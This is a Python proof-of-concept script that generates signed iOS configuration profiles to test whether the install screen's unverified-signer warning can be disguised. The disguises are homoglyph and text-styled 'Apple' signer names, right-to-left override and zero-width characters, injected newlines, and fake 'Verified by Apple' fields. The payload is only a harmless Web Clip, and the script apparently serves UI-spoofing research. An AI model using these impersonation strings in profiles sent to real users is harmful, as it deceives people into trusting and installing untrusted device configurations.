#!/usr/bin/env python3
# iOS profile-install UI attribution / display-spoof test generator (benign).
# Crypto is fine (self-signed -> "not verified"). This probes the DISPLAY logic:
# the signer CN and the profile's own name/organization are attacker-controlled
# strings rendered on the install sheet. If a crafted value can hide/soften the
# "Tidak Terverifikasi" warning or impersonate a trust indicator, that's a
# UI-spoofing finding. All payloads are a removable Web Clip only.
#
# Run: python3 gen-uispoof.py
import os, subprocess

HERE = os.path.dirname(os.path.abspath(__file__))
KEY  = os.path.join(HERE, "poc-key.pem")  # reused ephemeral key (gitignored)

def plist(display, org, desc, ident, url="https://example.com/clean"):
    return f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>PayloadContent</key>
  <array><dict>
    <key>PayloadType</key><string>com.apple.webClip.managed</string>
    <key>PayloadIdentifier</key><string>com.poc.webclip</string>
    <key>PayloadUUID</key><string>B2C3D4E5-F6A7-8901-BCDE-F12345678901</string>
    <key>PayloadVersion</key><integer>1</integer>
    <key>URL</key><string>{url}</string>
    <key>Label</key><string>PoC</string>
    <key>IsRemovable</key><true/>
  </dict></array>
  <key>PayloadDisplayName</key><string>{display}</string>
  <key>PayloadDescription</key><string>{desc}</string>
  <key>PayloadIdentifier</key><string>{ident}</string>
  <key>PayloadOrganization</key><string>{org}</string>
  <key>PayloadType</key><string>Configuration</string>
  <key>PayloadUUID</key><string>A1B2C3D4-E5F6-7890-ABCD-EF1234567890</string>
  <key>PayloadVersion</key><integer>1</integer>
</dict>
</plist>
'''

def make_cert(cn, org="Security Research", cert_path=None):
    subprocess.run(["openssl","req","-x509","-newkey","rsa:2048","-keyout",KEY,
                    "-out",cert_path,"-days","365","-nodes",
                    "-subj",f"/CN={cn}/O={org}/C=US"],
                   check=True, capture_output=True)

def sign(plist_bytes, cert_path, out_path):
    subprocess.run(["openssl","smime","-sign","-signer",cert_path,"-inkey",KEY,
                    "-certfile",cert_path,"-nodetach","-outform","der",
                    "-in","/dev/stdin","-out",out_path],
                   input=plist_bytes, check=True, capture_output=True)

def out(n): return os.path.join(HERE, n)

results=[]
def build(fname, cn, display, org, desc, note):
    cert = out("_cn.pem")
    try:
        make_cert(cn, org, cert)
    except subprocess.CalledProcessError:
        # openssl may reject some control chars in -subj; fall back to plain CN
        make_cert("Signer", org, cert)
    sign(plist(display, org, desc, "com.poc."+fname).encode(), cert, out(fname))
    os.remove(cert)
    results.append((fname, note))

print("=== Generating UI-attribution spoof profiles ===\n")

# s1: long CN to try to push "Tidak Terverifikasi" out of view / truncate.
build("s1-longcn.mobileconfig",
      "Apple Inc Trusted Verified Developer Enterprise Certification Authority Secure "+("A"*60),
      "System Update", "Apple Inc.",
      "Verified system component.",
      "Long CN: does the 'not verified' line truncate/scroll off?")

# s2: CN crafted to READ like a verified status next to the label.
build("s2-statuscn.mobileconfig",
      "Apple Inc.  \u2713 Verified",
      "Profil Sistem", "Apple Inc.",
      "Diverifikasi oleh Apple.",
      "CN contains checkmark + 'Verified' text -> reads as status")

# s3: RTL override in CN to reorder the displayed string.
build("s3-rtl.mobileconfig",
      "Apple\u202E ifitreV kadiT\u202C Inc",
      "Konfigurasi", "Apple Inc.",
      "Profil resmi.",
      "RTL override char in CN -> visual reordering of signer line")

# s4: newline / CR in CN to split the signer field.
build("s4-newline.mobileconfig",
      "Apple Inc.\nStatus: Verified",
      "Pembaruan", "Apple Inc.",
      "Aman untuk dipasang.",
      "Newline in CN -> inject a second visual line")

# s5: PayloadOrganization + DisplayName crafted as trust text (no cert trick).
build("s5-org-trust.mobileconfig",
      "Security Research",
      "\u2705 Verified by Apple", "Apple Inc. (Verified Publisher)",
      "This profile is digitally verified and safe.",
      "DisplayName/Org as trust indicators (user reads these first)")

# s6: homoglyph 'Apple' (Cyrillic A) + brand.
build("s6-homoglyph.mobileconfig",
      "\u0410pple Inc.",   # Cyrillic А
      "iOS Update", "\u0410pple Inc.",
      "Official update.",
      "Homoglyph CN (Cyrillic A) impersonating Apple")

# s7: zero-width + spacing to visually merge CN with the 'verified' label area.
build("s7-zwsp.mobileconfig",
      "Apple\u200bInc\u200b\u200b\u200b\u200bVerified",
      "Profil", "Apple Inc.",
      "Terverifikasi.",
      "Zero-width spaces padding the signer line")

print("Generated:\n")
for n,note in results:
    sz = os.path.getsize(out(n)) if os.path.exists(out(n)) else 0
    print(f"  {n:30s} {sz:5d}B  {note}")

print("\n=== On iOS install sheet, check for EACH: ===")
print("  * Is 'Tidak Terverifikasi' / red warning still clearly visible?")
print("  * Does the signer line read like a trust/verified status?")
print("  * Is the warning pushed off-screen, truncated, or reordered?")
print("  * Would a normal user believe this profile is trusted?")
print("\nFinding = the untrusted/red warning is hidden, softened, or the")
print("          attribution convincingly impersonates a trusted signer.")
